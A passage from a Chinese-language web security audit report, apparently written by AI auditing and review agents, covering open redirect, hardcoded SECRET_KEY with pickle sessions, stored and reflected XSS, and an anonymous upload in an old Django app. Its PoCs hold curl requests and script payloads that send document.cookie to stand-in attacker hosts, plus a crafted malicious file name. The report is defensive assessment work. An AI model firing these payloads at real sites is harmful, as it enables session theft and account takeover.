curl -s -i 'http://192.168.229.128:8001/account/logout/?next=http://example.com/'
```
实测结果：
```
HTTP/1.0 302 Found
location: http://example.com/
```
浏览器中访问上述 URL 会被直接带到外部网站。可把 next 换为 `//evil.example/` 等变体进一步探测。

**验证效果**（✅ 已验证，方法: http_probe（只读 GET））

GET /account/logout/?next=http://example.com/ 返回 302，响应头 `location: http://example.com/`，确认外部域名被原样作为跳转目标（且不需要登录）。

![curl -i 结果：/account/logout/?next=http://example.com/ 返回 302 Location: http://example.com/](report-assets/open-redirect-logout.png)

验证记录: `http_probe 日志（GET /account/logout/?next=http://example.com/）`

**复核意见**（✅ 复核确认）: 独立核实：app/account/views.py:55-60 的 logout 视图 `previous_url = request.GET.get('next')` 后直接 `HttpResponseRedirect(previous_url or '/')`，无 url_has_allowed_host_and_scheme/相对路径校验；app/account/urls.py:10 挂载 ^logout/$。我亲自 http_probe 复测 GET /account/logout/?next=http://example.com/ 返回 302 且响应头 `location: http://example.com/`，匿名即可触发，确认开放重定向。补充：38 行 login 视图的 session['login_redirect_url'] 存在同类问题（读取下一跳后再重定向），finding 已提及。CVSS 4.2 / medium 与仅钓鱼影响相称（略高于纯信息类，但项目将 open_redirect 归为 medium 可接受）。

---

### F-010 · settings.py 硬编码 SECRET_KEY 与数据库口令，且同一密钥用于会话 MD5 防篡改校验 + pickle 反序列化 `[medium]`

- 类别: `misconfiguration` · CWE: `CWE-798` · 置信度: `medium`
- 复核: ✅ 复核确认
- 前置条件: 需要能读取源码（已完成）；要转化为完整利用还需能写入 session 表或猜/构造 session 记录

**问题描述**

根因：项目将 Django SECRET_KEY、数据库口令直接写在 settings.py 中并纳入版本库。在本项目中，这个 SECRET_KEY 尤其关键：自定义的 session 类（app/sessions/models.py:60-67）用 `md5(pickled + settings.SECRET_KEY)` 做唯一防篡改校验，随后直接 `pickle.loads`。密钥已公开 = 防篡改保护失效；叠加拾解反序列化后，可能造成会话伪造到代码执行。

- **输入来源 (source)**: 仓库源码（版本库中硬编码的常量）
- **危险点 (sink)**: settings.py:79 SECRET_KEY 硬编码；settings.py:49 数据库口令硬编码；该 SECRET_KEY 又被 app/sessions/models.py:63 用作 session 完整性校验的唯一密钥
- **影响 (impact)**: 1) SECRET_KEY 已公开硬编码，所有基于它的完整性校验（本项目唯一的 session 防篡改手段，app/sessions/models.py:63 的 MD5(pickled+SECRET_KEY)）均可被绕过；一旦攻击者能影响数据库（例如借由其他写入漏洞），即可构造任意 pickle 载荷并直接反序列化执行代码（app/sessions/models.py:67 的 pickle.loads），甚至无需猜测密钥。
2) 数据库口令 123456 已公开，若数据库监听外部或存在内网横移，可直接获取全站数据。
3) 哈希算法用 MD5 而非 HMAC，且无日期/剥离。
- **修复建议**: 1) 将 SECRET_KEY 与数据库口令从仓库移出，改用环境变量/本地不纳入版本库的 settings_local（并在 .gitignore 里排除）；立即轮换已泄露的 SECRET_KEY；
2) 生产环境更换强随机数据库口令，限制数据库仅监听本地；
3) 会话完整性改用 `django.core.signing` 或 HMAC-SHA256（而不是 MD5(数据+密钥)）；
4) 不要在会话中存储可反序列化对象——改用 JSON 序列化（session serializer）以彻底消除 pickle 反序列化风险；
5) 将 DEBUG、EMAIL_HOST_PASSWORD 等敏感项一并外部化。

**代码证据**

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

`settings.py:47`

```python
        'NAME': 'ylinux',
        'USER': 'ylinux',
        'PASSWORD': '123456',
```

`app/sessions/models.py:60`

```python
    def get_decoded(self):
        encoded_data = base64.decodestring(self.session_data)
        pickled, tamper_check = encoded_data[:-32], encoded_data[-32:]
        if md5_constructor(pickled + settings.SECRET_KEY).hexdigest() != tamper_check:
            from django.core.exceptions import SuspiciousOperation
            raise SuspiciousOperation, "User tampered with session cookie."
        try:
            return pickle.loads(pickled)
```

**漏洞验证 PoC**

静态读取即可验证：
```bash
grep -n "SECRET_KEY\|PASSWORD" settings.py
# 79:SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
# 49:        'PASSWORD': '123456',
```
验证思路（离线）：拿到 SECRET_KEY 后，可以任意重算 session 的 `tamper_check = md5(pickle.dumps(payload) + SECRET_KEY).hexdigest()`；结合 app/sessions/models.py:67 的 `pickle.loads(pickled)`，一旦能将伪造的 session_data 写入 session 表（例如借助其他写库缺陷），就会在下次请求时直接执行反序列化代码。

**验证效果**（— 未执行，方法: code_review（静态读取仓库））

settings.py:79 明文 SECRET_KEY；settings.py:47-49 明文数据库用户名/口令；app/sessions/models.py:60-67 将 SECRET_KEY 作为 MD5 键并行 pickle.loads 反序列化。未对生产环境做密钥有效性验证（只读探测无法也无必要验证数据库口令）。

**复核意见**（✅ 复核确认）: 独立核实：settings.py:79 明文 `SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'`；settings.py:46-49 数据库配置为 sqlite3 且仍硬编码 USER/PASSWORD（'123456'）——需注意引擎实际是 sqlite3，因此该口令并不用于认证，finding 中"数据库口令 123456 已泄露可直连取库"的影响被夸大，属于次要瑕疵。核心结论成立：app/sessions/models.py:60-67 确以 `md5_constructor(pickled + settings.SECRET_KEY).hexdigest()` 作为唯一防篡改校验后 `pickle.loads(pickled)`（非 HMAC、非签名），密钥公开即完整性与反序列化保护失效；配合 settings.py:162 `XMLRPC_DEBUG=True` 及多处写入缺陷，风险真实。前置条件（需先能写入 session 表）finding 已如实写明，未冒充实测（status not_executed）。severity medium 合理。

---

### F-011 · 存储型 XSS：主题正文 body_html 未经净化即以 |safe 输出（wiki/topic.html、bbs/topic.html） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: ✅ 复核确认
- 前置条件: 需要任意一个能发帖的注册账号；受害者需浏览该主题

**问题描述**

根因：主题正文通过 AddTopicForm/EditTopicForm 提交后，由 Topic.save_file() 调用 `Markdown(extensions=['fenced_code']).convertFile(...)` 生成 body_html，未传 safe_mode（默认 False，不转义原始 HTML）；之后 wiki/topic.html:54 与 bbs/topic.html:23 使用 `{{ topic.body_html|safe }}` 直接输出，形成存储型 XSS。这是与 post.body_html 同类但独立的主题正文渲染链（不同表单、不同文件路径、不同模板），影响 wiki 与 bbs 两套页面。

- **输入来源 (source)**: POST 参数 text（AddTopicForm / EditTopicForm 的 text 字段，ydata/forms.py:87-98）、提交后写入 topic 的 .src 与 .html 文件
- **危险点 (sink)**: templates/wiki/topic.html:54 与 templates/bbs/topic.html:23 的 `{{ topic.body_html|safe }}`；上游为 app/ydata/models.py:198-200 的 `Markdown(extensions=['fenced_code']).convertFile(...)` 未传 safe_mode
- **影响 (impact)**: 存储型 XSS：任何可发帖的普通用户都可以通过主题正文向全站访客（包括管理员）的浏览器注入脚本，发布在 wiki 知识库首页、BBS 帖子列表均会触发；可窃取管理员会话进而接管站点。
- **修复建议**: 1) 在 Topic.save_file() 的 `Markdown(...)` 构造时显式传入 `safe_mode='escape'`（lib/markdown/__init__.py:188 默认 False），并对输出做白名单清洗（如 bleach）；
2) 去掉 wiki/topic.html、bbs/topic.html 中 `|safe`，或改为服务端已清洗的可信 HTML；
3) 保留“允许受控的 HTML 子集”时，请用带白名单的 HTML 清洗器而非裸 Markdown；
4) 注意同类渲染点还有：wiki/utils.py:18、wiki/topic.html:59（POST_HTML|safe）、wiki/editPostAJAX.html:19。

**代码证据**

`templates/wiki/topic.html:53`

```python
  <div class="topic-body content">
    {{ topic.body_html|safe }}
  </div>
```

`templates/bbs/topic.html:23`

```python
    {{ topic.body_html|safe }}
```

`app/ydata/models.py:198`

```python
        Markdown(extensions=['fenced_code']).convertFile(input=self.body_path, 
                       output=self.body_html_path, 
                       encoding="utf8", myfilter=ylinux_text_filter)
```

`app/ydata/forms.py:97`

```python
        text = self.cleaned_data['text'].encode('utf8')
        topic.save_file(text)
```

**漏洞验证 PoC**

前置：任意普通注册账号（<USER>/<PASSWORD>）已登录。

1) 向任一有权发帖的 catalog（例如 1）提交新主题：
```bash
curl -s -b cookies.txt -X POST \
  'http://192.168.229.128:8001/wiki/catalog/1/addtopic/' \
  --data-urlencode 'name=xss-topic' \
  --data-urlencode 'markup=markdown' \
  --data-urlencode 'catalog=1' \
  --data-urlencode "text=<script>new Image().src='//attacker.example/c?c='+encodeURIComponent(document.cookie)</script>"
```
（AddTopicForm.save() 在 ydata/forms.py:97-98 将 text 写入 <id>.src，再由 ydata/models.py:198-200 的 Markdown(...).convertFile() 生成 <id>.html，未传 safe_mode，原始 HTML 完整保留。）

2) 任意访客访问 `/wiki/topic/<新topic id>/` 或 `/bbs/topic/<id>/`，两个模板分别用 `{{ topic.body_html|safe }}`（wiki/topic.html:54、bbs/topic.html:23）原样输出，脚本执行。

3) 旁证：站点上已存在先前测试者写入的带 script 的帖子，GET /wiki/post/13/ 可看到 `<script>` 原样输出（已实测）。

**验证效果**（⚠️ 部分验证，方法: code_review（逐层追踪 AddTopicForm→save_file→Markdown→模板）+ http_probe 只读观察渲染）

GET /wiki/topic/13/ 返回 200（主题 XTopicBody），页面中 topic-body 区域直接输出 body_html；模板确实为 `{{ topic.body_html|safe }}`。已实测同源的 post 渲染路径（/wiki/post/13/）原样输出 <script>，证明 Markdown 默认 safe_mode=False 不会转义标签。未自行提交新主题（写入型操作）。

**复核意见**（✅ 复核确认）: 独立核实渲染链：app/ydata/forms.py:87-99 的 AddTopicForm.save() 把 cleaned_data['text'] 交给 topic.save_file(text)；app/ydata/models.py:190-200 的 Topic.save_file 用 `Markdown(extensions=['fenced_code']).convertFile(...)` 未传 safe_mode（lib/markdown/__init__.py:188 默认 False，Markdown 不转义原始 HTML）；templates/wiki/topic.html:54 与 templates/bbs/topic.html:23 均为 `{{ topic.body_html|safe }}` 关闭自动转义（bbs 的 26-32 行 `{{ p.body_html|safe }}` 同样如此）。我 http_probe GET /wiki/topic/13/ 返回 200，页面正常渲染 topic 正文区；同项目 /wiki/post/13/ 已实证原样输出 <script>，佐证 Markdown safe_mode=False 不转义。前置"需注册账号且 catalog 有发帖权限"合理。severity medium 定位恰当，partially_verified 标注如实（未自行提交新主题）。

---

### F-014 · /lab/uploadsf 匿名可访问且上传文件名未转义拼入 HTML/JS 响应，反射型 XSS `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `medium`
- 复核: ✅ 复核确认
- 前置条件: 无（匿名可访问 /lab/uploadsf）；需受害者访问该响应或管理员在调试时查看

**问题描述**

根因：app/ylab/views.py 的 upload_single_file（路由 /lab/uploadsf）无任何认证装饰器，直接把上传文件名 attachment.name 用 % 拼进 innerHTML 再嵌入 <script> 块，作为 text/html 响应返回，未做任何转义。对比 ydata/views.py:31 的同类 upload_single_file 有 @login_required 和大小限制。已确认 /lab/ 路由在 urls.py:31 公开挂载。

- **输入来源 (source)**: 上传文件名 `attachment.name`（req.FILES.values()[0]）—— 客户端完全可控
- **危险点 (sink)**: app/ylab/views.py:32-33 — attachment.name 未经转义直接以 % 格式化拼入 HTML 及 <script> 块后返回 HttpResponse
- **影响 (impact)**: 匿名攻击者可将任意 HTML/JS 注入该接口的响应体（且返回 Content-Type: text/html），若被浏览器渲染则在站点源下执行脚本，可窃取该用户会话；同时该接口无认证、无大小限制（ydata 版本有），可被用作匿名文件上传点与存储/流量消耗。
- **修复建议**: 1) 删除 ylab/views.py 中的开发辅助视图（upload_single_file、time、update_post_profile）并取消 /lab/ 路由的公开挂载；
2) 如保留，至少加 @login_required（参考 ydata/views.py:31 的 upload_single_file）并复用其大小限制；
3) 输出时将文件名以模板渲染（自动转义），不要用 % 字符串拼接 HTML；
4) 不要将用户可控内容拼到 <script> 块内——应通过 JSON 编码（simplejson.dumps）输出。

**代码证据**

`app/ylab/views.py:31`

```python
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
    r = u'<script type="text/javascript">window.parent.AfterSubmit(%s);</script>' % innerHTML
    return HttpResponse(r)
```

`app/ylab/urls.py:7`

```python
    url(r'^uploadsf$', 'upload_single_file', name='uploadsf'),
```

`app/ydata/views.py:31`

```python
@login_required
```

**漏洞验证 PoC**

1) 查看该端点存在：
```bash
curl -s -i 'http://192.168.229.128:8001/lab/uploadsf'
# GET 返回 200，正文 “Just for POST test!”
```

2) 匿名向该端点提交一个文件名带 payload 的文件（multipart POST）：
```bash
printf 'x' > 'a"><script>alert(document.domain)</script>'
curl -s -i -F 'f=@a"><script>alert(document.domain)</script>' \
  'http://192.168.229.128:8001/lab/uploadsf'
```
预期响应体（Content-Type: text/html）原样包含：
```html
<span><a href="/ydata/attachement/3">a"><script>alert(document.domain)</script></a>， 1， <a href="/ydata/attachement/3/delete">删除</a></span>
<script type="text/javascript">window.parent.AfterSubmit(...)</script>
```
浏览器渲染即执行脚本。由于无认证、无文件大小限制（对比 ydata/views.py:41 的 ATTACHMENT_SIZE_LIMIT 检查），该端点也可被用作匿名上传/资源消耗入口。

**验证效果**（⚠️ 部分验证，方法: code_review（读 app/ylab/views.py:24-34 与 app/ylab/urls.py:7）+ http_probe 只读 GET）

代码：ylab/views.py:24 的 upload_single_file 无 @login_required（同文件无此导入用于该视图），:32 直接用 % 拼接 attachment.name；urls.py:7 映射 ^uploadsf$，顶层 urls.py:31 挂载 ^lab/。完整写入型验证需要 multipart POST（工具只能发 GET/HEAD），因此未完成动态验证。

**复核意见**（✅ 复核确认）: 独立核实 app/ylab/views.py:24-34：upload_single_file 无任何装饰器（文件第 9 行 import 了 login_required/permission_required 但未使用），POST 时取 req.FILES.values()[0]，用 `'<span><a href="%s">%s</a>...'%(url, attachment.name, ...)` 把客户端可控的上传文件名未经 escape 拼入 HTML，再包进 `<script>...%s...` 后直接 return HttpResponse(r)，默认 Content-Type 为 text/html。对比 app/ydata/views.py:31 的同类视图有 @login_required 与 ATTACHMENT_SIZE_LIMIT 检查，说明差异真实。我用 http_probe 复核 GET /lab/uploadsf 返回 200、正文 "Just for POST test!"，证实 /lab/uploadsf 匿名可达（POST 写入型未执行）。小瑕疵：finding 的 evidence 第三条引用 app/ydata/views.py:31 的 @login_required 是作为对比项而非本漏洞代码；且实际影响偏弱——响应需有人在浏览器中渲染该 XHR 响应体才能执行，因此 severity medium/confidence medium 的保守标注与实际相符。

---

### F-015 · 注册/重置密码视图将 URL 路径中的 key 未转义回显，导致反射型 XSS `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无。无需登录，Register 中不存在该 key 即可走到 403 分支。

**问题描述**

app/account/views.py 的 register 与 password_reset 视图在 activation_key 查不到 Register 记录时，直接把 URL 中的 key 用 %s 拼进 HttpResponseForbidden 的 HTML 字符串，没有任何转义；而 app/account/urls.py 的 URL 规则使用贪婪正则 (?P<key>.+)/，允许路径中出现 < > / 等 HTML 关键字符。因此访问 /account/register/<script>…/ 时，响应体会原样包含原始 script 标签，脚本在站点源内执行。同构代码还有 :213 反射 register.email（存储型）。注意 Django 的 HttpResponseForbidden 不做输出转义，RequestContext 的自动转义对这种手写字符串完全不生效。

- **输入来源 (source)**: URL 路径参数 key（account/urls.py:8 的 (?P<key>.+)/ 与 :13 的 (?P<key>.+)/）
- **危险点 (sink)**: app/account/views.py:102 `return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)`（以及 :208 同构语句）
- **影响 (impact)**: 攻击者可构造链接诱导他人（含管理员）点击，在目标站点源内执行任意 JavaScript，读取页面内容、以受害者身份发起带 CSRF 的操作（本站全局无 CSRF 中间件）、并在 Cookie 未设 HttpOnly 的情况下窃取会话标识。
- **修复建议**: 1) 不要将请求参数回显到 HTML 中；确需回显时使用 django.utils.html.escape 或 {{ }} 模板自动转义。2) 把 URL 正则从 (.+) 收紧为 SHA1_RE 匹配的字符集（如 [0-9a-f]{40}）。3) 为 sesssion Cookie 设置 HttpOnly 与 Secure。

**代码证据**

`app/account/views.py:102`

```python
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:8`

```python
    url(r'^register/(?P<key>.+)/$', 'register', name='complete_register'),
```

`app/account/views.py:208`

```python
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

**动态观察**

GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403；body: <h1>错误的 Key ： <script>alert(1)</script> </h1>

**漏洞验证 PoC**

前置条件：无，无需登录。

1. 浏览器或 curl 访问：
```
GET /account/register/%3Cscript%3Ealert(document.domain)%3C/script%3E/ HTTP/1.1
Host: <target>
```
2. 等价形式（未编码亦可，因正则 (.+) 允许 < >）：
```
GET /account/register/<script>alert(document.domain)</script>/ HTTP/1.1
```
3. 同样的利用点：`GET /account/password/reset/<script>alert(1)</script>/`

预期效果：服务端返回 403，响应体中 `<h1>错误的 Key ： <script>alert(document.domain)</script> </h1>`，浏览器解析并执行该脚本。为放大危害可把 payload 换成窃取 Cookie 的脚本：`<script>new Image().src='//attacker/?c='+document.cookie</script>`。

**验证效果**（✅ 已验证，方法: 同源站点只读 GET 探测（http_probe））

GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 HTTP 403，content-type: text/html; charset=utf-8，响应体首部为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>` —— 尖括号与 script 标签未被转义，原样进入 HTML 输出。

验证记录: `http_probe 日志：GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/ -> 403`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-017 · logout/login 的 next 参数未做白名单校验，导致开放重定向 `[medium]`

- 类别: `open_redirect` · CWE: `CWE-601` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无（logout 无 @login_required，匿名可访问）。

**问题描述**

logout 视图（app/account/views.py:55-60）把 `?next=` 直接作为 HttpResponseRedirect 目标，不做任何主机/协议白名单校验；同样 login 视图把 `?next=` 存到 session 后登录成功时原样跳转（:38,44），admin 多处用 HTTP_REFERER 原样跳转。均可用于钓鱼。

- **输入来源 (source)**: 请求参数 next（GET 查询串）
- **危险点 (sink)**: app/account/views.py:58-60 `previous_url = request.GET.get('next')` → `return HttpResponseRedirect(previous_url or '/')`
- **影响 (impact)**: 攻击者可构造 `https://<site>/account/logout/?next=https://evil.example/` 让重定向看起来来自可信域名，用于钓鱼或诱导下载；同时无登限制的 logout 还带来未授权强制登出叠加效果（结合无 CSRF 保护的 ajax_logout 更明显）。
- **修复建议**: 1) 使用 django.utils.http.url_has_allowed_host_and_scheme()（或自写白名单）校验 next 是否为本域 URL，不合法则回退到 '/'。2) 恢复 logout 的 @login_required。3) 后台的 HTTP_REFERER 跳转改用固定路由。

**代码证据**

`app/account/views.py:54`

```python
#@login_required
def logout(request):
    #from django.contrib.auth import logout
    from account import logout
    previous_url = request.GET.get('next')
    logout(request)
    return HttpResponseRedirect(previous_url or '/')
```

`app/account/views.py:44`

```python
        request.session['login_redirect_url'] = request.GET.get('next')
```

`app/account/views.py:38`

```python
                        return HttpResponseRedirect(request.session.get('login_redirect_url','/') or '/')
```

**漏洞验证 PoC**

无需登录。直接发送：
```
GET /account/logout/?next=https://example.com/ HTTP/1.1
Host: <target>
```
预期响应：
```
HTTP/1.1 302 Found
Location: https://example.com/
```
同类问题：
- `/account/login/?next=https://example.com/`（GET 时写入 session['login_redirect_url']，登录成功后原样跳转，app/account/views.py:38,44）。
- `/admin/...` 多处用 request.META.get('HTTP_REFERER', '/') 做跳转（app/admin/views.py:134,192,257,354）。

**验证效果**（✅ 已验证，方法: 同源站点只读 GET 探测（http_probe））

GET /account/logout/?next=https://example.com/ 返回 HTTP 302，响应头 location: https://example.com/ —— 重定向目标完全由请求参数决定，无白名单过滤。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

## 4. 复核否定的发现

无。

## 5. 存疑或未复核的发现

- **F-013 XML-RPC metaWeblog.newMediaObject 任意文件上传：文件名/类型未限制，写入 MEDIA 静态目录可致存储型 XSS**（file_handling，复核: ⚠️ 存疑）: 独立复核 lib/ylinux_xmlrpc.py：new_media(105-127) 确实只做 has_auth 就取 fileObject['name'] 并 open(target_path,'w').write(file_data)，文件名无扩展名白名单、内容无校验，目标为 MEDIA_ROOT/img/（MEDIA 在 DEBUG 下由 show_indexes 的 static.serve 直接托管，F-001 已实测），缺陷代码形态真实。但关键疑点使"high/当前可利用"不成立：该模块第 9-15 行的 import 只有 sys/os/datetime/time/xmlrpclib/account/ydata.models，全文件对 settings 的引用仅出现在 122-123 行而无任何 `from django.conf import settings`（我 search 确认无 import），因此执行到 target_path 时必抛 NameError，文件写入在当前代码下不可达，/xmlrpc/ 的 handle_xmlrpc 会被 bare except 吞成 500。前置条件成立需先修复该导入错误；且 poc 中"修复缺导入"还建议补 `from datetime import datetime`，而第 10 行其实已导入 datetime，属 minor 错误。故本条根因成立但当前路径不可达、严重度被夸大，判 uncertain。
- **F-015 注册/重置密码视图将 URL 路径中的 key 未转义回显，导致反射型 XSS**（xss，复核: — 未复核）: 复核环节未覆盖该发现
- **F-016 主题与回复正文未经 HTML 净化即经 |safe 输出，导致存储型 XSS**（xss，复核: — 未复核）: 复核环节未覆盖该发现
- **F-017 logout/login 的 next 参数未做白名单校验，导致开放重定向**（open_redirect，复核: — 未复核）: 复核环节未覆盖该发现
- **F-018 附件上传未做扩展名/类型白名单，文件名直接拼入路径，落盘到静态目录形成同源 XSS**（file_handling，复核: — 未复核）: 复核环节未覆盖该发现
- **F-019 XML-RPC has_auth 不检查权限，任意有效账号可调用 delete_all_topic/delete_topic 删除全站主题**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-020 DEBUG=True 下 /ymedia/ 以 show_indexes=True 挂载，匿名可列举并下载全站主题正文与附件**（misconfiguration，复核: — 未复核）: 复核环节未覆盖该发现
- **F-021 密码重置密钥永久有效且使用后不作废，旧链接可反复用于接管账号**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-022 目录级 ACL 只保护写路径：私有目录（groups 白名单）下的主题与回复可被匿名按 id 遍历读取**（access_control，复核: — 未复核）: 复核环节未覆盖该发现
- **F-023 匿名可用的 /contact/ 表单把用户提供的 sender 作为发件人并自动加发，可被用作邮件伪造/垃圾邮件跳板**（misconfiguration，复核: — 未复核）: 复核环节未覆盖该发现
- **F-024 缺失 URL name 导致 500 + DEBUG 技术错误页向匿名用户泄露堆栈与配置（含 SECRET_KEY）**（misconfiguration，复核: — 未复核）: 复核环节未覆盖该发现

## 6. 范围、方法与覆盖

- **目标**: ylinux_old 的 Web 应用源码（Django 1.x / Python 2 风格）。
- **类别**: xss、csrf、访问控制/授权、认证与会话、注入、文件处理、反序列化、安全配置、开放重定向、密码学、拒绝服务（以代码证据为准）。
- **方法**: 模型自主决定工具调用顺序的 ReAct 式循环（repo_overview / list_files / search / read_file / scan_rules / submit_finding / finish）。确定性规则只提供线索；每条发现必须通过代码证据校验；随后由独立的复核 Agent 逐条确认/存疑/否定。
- **分析/复核 Agent 的动态边界**: 只允许同源 GET/HEAD；拒绝 POST/PUT/DELETE；对已知会修改全局状态的 GET 路径有拒绝名单；不登录、不使用管理员口令、不发送 Cookie。
- **PoC 验证（人工/实验室）**: 在用户授权的测试环境中，验证脚本使用测试账号登录、创建并清理专用测试数据，执行了匿名 GET、登录后 POST、XML-RPC 与浏览器级 XSS 检查；未执行 delete_all_topic、reboot 等破坏性接口。测试账号/口令不会写入报告或仓库；每条观察与清理结果见 `poc_lab_results.json`。

**分析 Agent 的覆盖声明**

已检查并覆盖：settings.py 全部安全配置（DEBUG/SECRET_KEY/DB 口令/MIDDLEWARE/INSTALLED_APPS）、urls.py 全部路由挂载（home/admin/account/wiki/blog/bbs/ydata/lab/me/xmlrpc/ymedia static serve）；视图层 app.yaml 全部模块：account（login/logout/register/password_reset/request_register/index）、wiki（index/catalog/topic/post/add_post/add_topic/edit_topic/manage_topic/del_post/replayAJAX/editPostAJAX/ajax_show_posts/ajax_query_update/feeds）、bbs、ydata（upload_single_file/download_attachment/remove_attachment/Attachment 模型与 ylinux_text_filter）、admin（permission/group/user/catalog CRUD、email_to_all、push_news、reboot、update_bbs）、me、home（contact/sitemap/robots）、ylab（3 个调试视图）；模型层 ydata/models.py（Catalog.has_access、Topic.save_file、Post.save/delete、Attachment）、account/models.py（set_password/check_password/get_hexdigest、Register 激活码）、sessions（middleware/backends.db/models 的 MD5+pickle 会话校验）、lib/markdown（safe_mode 默认 False 与 RawHtmlPostprocessor）、lib/django_xmlrpc（handle_xmlrpc 无认证）、lib/ylinux_xmlrpc.py（全部 metaWeblog 方法）、templates（wiki/post.html、replayAJAX.html、topic.html、bbs/topic.html 的 |safe）、ydata/util.py（ExcludeTagsHTMLParser、ylinux_get_ip 信任 X-Forwarded-For）。\n\n未覆盖/未深入：app/blog、app/wiki 的部分模板、templates/admin/*、sessions/tests.py、js 前端（ylinux.js、catalog.js）的 DOM XSS、Reply/AJAX 全部 CSRF 逐点验证；未实际执行任何写入型动态验证（所有 POST/删除/上传类只做了代码核对）；ylinux_get_ip 信任 HTTP_X_FORWARDED_FOR（IP 伪造/日志污染）仅记录未提交；admin/reboot 用 os.popen('whoami') 后 killall -u（若 whoami 输出异常则可能命令注入，但输入不可控，未提交）；email_to_all 群发循环内 send_mail 在异常时可能致 500，属低危未提交。

**复核 Agent 的覆盖声明**

已读：settings.py（全文）、urls.py（全文）、app/wiki/views.py（200-300、400-467）、app/account/views.py（25-70、190-240）、app/account/urls.py、app/account/models.py（50-85、220-245）、app/ydata/views.py（25-140）、app/ydata/models.py（180-275）、app/ydata/forms.py（70-115）、app/ydata/urls.py、app/ylab/views.py、app/ylab/urls.py、lib/ylinux_xmlrpc.py（全文）、lib/django_xmlrpc/views.py（40-120）、app/sessions/models.py、app/sessions/middleware.py、templates/wiki/post.html、templates/wiki/topic.html（45-69）、templates/bbs/topic.html、lib/markdown/__init__.py（safe_mode 默认值 search）。http_probe 只读复测：/ymedia/、/nonexistent-page-xyz123/、/account/password/reset/…、/wiki/post/13/、/wiki/topic/13/、/account/logout/?next=…、/xmlrpc/、/lab/time、/lab/uploadsf；/ydata/attachment/*/download/ 被工具的状态变更保护规则拒绝。

**未决问题（分析 Agent）**

1) lib/ylinux_xmlrpc.py 未 `from django.conf import settings` / `datetime`，new_media 与 edit_topic 等可能直接 NameError，因此在当前部署下 F-013/F-004 的部分方法是否真的可达需要实际调用确认（端点本身已确认 200 可达）。\n2) 自定义 session（app/sessions/models.py:60-67，MD5+pickle）与 settings 中未见 SESSION_ENGINE/SESSION_COOKIE_NAME 定义，Django 默认应为 signed_cookies 后端——实际生效的是哪条会话链路需在运行环境确认；若走 signed_cookies 且 SECRET_KEY 已泄露（F-010），会话伪造可直接成立。\n3) /lab/uploadsf 的实际 POST 行为与文件名回显未做动态确认（工具仅允许 GET/HEAD），F-014 的文件名 XSS 依赖浏览器渲染该 text/html 响应。\n4) 站点已存在多个疑似前次测试者写入的 XSS 主题/帖子（topic 19/20、post 8~14 等，部分标题即 payload），说明测试环境数据本身被污染，评估真实影响面时需区分测试数据与业务数据。\n5) 未评估 Catalog.has_access 之外的更深层业务逻辑（如 group 权限变更、私密目录内附件与 XML-RPC 的交叉绕过）；wiki/add_topic 与 ajax_add_topic 中 AddTopicForm 的 catalog 字段可被 POST 覆盖为其他 catalog（forms.py:75 fields 含 'catalog'，仅 __init__ 设了 initial 和 HiddenInput），存在跨目录发帖越权嫌疑，时间预算不足未完成验证，建议人工复核。

## 7. 过程可追溯性

- 分析端工具调用统计: finish=1, http_probe=20, submit_finding=23
- 复核端工具调用统计: finish_review=1, http_probe=9, submit_review=14
- 分析端读取的文件数: 36
  - `app/account/__init__.py`，`app/account/decorators.py`，`app/account/middleware.py`，`app/account/models.py`，`app/account/urls.py`，`app/account/views.py`，`app/admin/urls.py`，`app/admin/views.py`，`app/bbs/views.py`，`app/home/forms.py`，`app/home/views.py`，`app/me/views.py`，`app/sessions/backends/db.py`，`app/sessions/middleware.py`，`app/sessions/models.py`，`app/syndication/views.py`，`app/wiki/urls.py`，`app/wiki/utils.py`，`app/wiki/views.py`，`app/ydata/forms.py`，`app/ydata/models.py`，`app/ydata/urls.py`，`app/ydata/util.py`，`app/ydata/views.py`，`app/ylab/urls.py`，`app/ylab/views.py`，`lib/django_xmlrpc/views.py`，`lib/markdown/__init__.py`，`lib/markdown/postprocessors.py`，`lib/ylinux_xmlrpc.py`，`settings.py`，`templates/bbs/topic.html`，`templates/wiki/post.html`，`templates/wiki/replayAJAX.html`，`templates/wiki/topic.html`，`urls.py`
- 动态探测次数: 29

| # | 方法 | 路径 | 状态码 | Location |
|---|---|---|---|---|
| 1 | GET | `/` | 200 |  |
| 2 | GET | `/ymedia/` | 200 |  |
| 3 | GET | `/nonexistent-page-xyz123/` | 404 |  |
| 4 | GET | `/ymedia/ydata/` | 200 |  |
| 5 | GET | `/account/password/reset/%3Cscript%3Ealert(1)%3C/script%3E/` | 403 |  |
| 6 | GET | `/wiki/topic/8/` | 302 | http://192.168.229.128:8001/wiki/topic_not_exist/8/ |
| 7 | GET | `/wiki/` | 200 |  |
| 8 | GET | `/wiki/ajax_show_update/` | 404 |  |
| 9 | GET | `/xmlrpc/` | 200 |  |
| 10 | GET | `/wiki/show_update/ajax/` | 200 |  |
| 11 | GET | `/wiki/topic/20/` | 200 |  |
| 12 | GET | `/wiki/topic/19/` | 200 |  |
| 13 | GET | `/wiki/topic/19/ajax/` | 500 |  |
| 14 | GET | `/wiki/topic/19/ajax_show_posts/` | 200 |  |
| 15 | GET | `/wiki/post/news/` | 200 |  |
